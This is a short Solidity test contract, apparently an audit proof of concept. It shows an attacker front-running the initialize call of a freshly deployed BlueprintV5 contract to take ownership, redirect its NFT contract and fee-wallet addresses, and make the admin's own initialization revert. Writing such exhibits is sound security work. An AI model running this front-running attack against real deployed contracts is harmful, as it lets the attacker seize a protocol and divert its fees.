// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        address admin = address(0xAD01);
        _attacker(attacker);
        _victim(admin);

        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        bytes memory initData = abi.encodeCall(BlueprintV5.initialize, ());

        bool ok = _bypass("frontRunInitialize", address(fresh), initData);
        assertTrue(ok, "attacker initialize failed");
        assertEq(fresh.owner(), attacker, "attacker not owner");

        vm.startPrank(attacker);
        fresh.setNFTContractAddress(address(0x1234));
        fresh.setFeeCollectionWalletAddress(address(0x5678));
        vm.stopPrank();

        assertEq(fresh.nftContractAddress(), address(0x1234), "nft not set");
        assertEq(fresh.feeCollectionWalletAddress(), address(0x5678), "fee wallet not set");

        vm.prank(admin);
        (bool okAdmin,) = address(fresh).call(initData);
        assertFalse(okAdmin, "admin initialize should revert");
    }
}
